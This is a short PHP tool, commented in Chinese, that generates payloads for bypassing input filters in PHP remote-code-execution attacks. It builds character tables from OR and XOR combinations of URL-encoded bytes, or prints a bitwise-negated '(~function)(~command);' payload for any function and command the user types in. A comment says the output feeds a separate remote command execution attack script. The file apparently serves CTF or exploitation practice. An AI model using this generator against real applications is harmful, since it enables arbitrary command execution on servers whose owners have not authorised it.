<?php
 
//或
function orRce($par1, $par2){
    $result = (urldecode($par1)|urldecode($par2));
    return $result;
}
 
//异或
function xorRce($par1, $par2){
    $result = (urldecode($par1)^urldecode($par2));
    return $result;
}
 
//取反
function negateRce(){
    fwrite(STDOUT,'[+]your function: ');
 
    $system=str_replace(array("\r\n", "\r", "\n"), "", fgets(STDIN));
 
    fwrite(STDOUT,'[+]your command: ');
 
    $command=str_replace(array("\r\n", "\r", "\n"), "", fgets(STDIN));
 
    echo '[*] (~'.urlencode(~$system).')(~'.urlencode(~$command).');';
}
 

function generate($mode, $preg='/[0-9]/i'){
    if ($mode!=3){
        $myfile = fopen("可用字符映射表.txt", "w");
        $contents = "";
 
        for ($i=0;$i<256;$i++){
            for ($j=0;$j<256;$j++){
                if ($i<16){
                    $hex_i = '0'.dechex($i);
                }else{
                    $hex_i = dechex($i);
                }
                if ($j<16){
                    $hex_j = '0'.dechex($j);
                }else{
                    $hex_j = dechex($j);
                }
                if(preg_match($preg , hex2bin($hex_i))||preg_match($preg , hex2bin($hex_j))){
                    echo "";
                }else{
                    $par1 = "%".$hex_i;
                    $par2 = '%'.$hex_j;
                    $res = '';
                    if ($mode==1){
                        $res = orRce($par1, $par2);
                    }else if ($mode==2){
                        $res = xorRce($par1, $par2);
                    }
 
                    if (ord($res)>=32&ord($res)<=126){
                        $contents=$contents.$res." ".$par1." ".$par2."\n";
                    }
                }
            }
 
        }
        fwrite($myfile,$contents);
        fclose($myfile);
    }else{
        negateRce();
    }
}
generate(3,'/\;|[a-z]|\`|\%|\x09|\x26|\>|\</i');
//1代表模式，后面的是过滤规则
//mode=1代表或，2代表异或，3代表取反
//取反的话，就没必要生成字符去跑了，因为本来就是不可见字符，直接绕过正则表达式
//3的时候是自己输入命令然后直接显示在窗口，要手动复制到txt中
//生成txt后用远程命令执行攻击脚本.py
?>
